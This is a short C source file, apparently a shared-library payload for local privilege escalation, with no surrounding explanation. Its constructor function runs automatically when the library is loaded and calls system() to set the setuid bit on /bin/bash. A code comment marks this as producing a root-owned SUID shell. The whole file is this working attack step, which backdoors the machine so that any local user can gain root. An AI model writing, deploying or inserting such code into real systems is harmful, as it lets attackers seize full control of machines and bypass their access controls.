#include <stdlib.h>

__attribute__((constructor))
void init(void) {
    system("chmod 4755 /bin/bash");   // bash SUID root
}
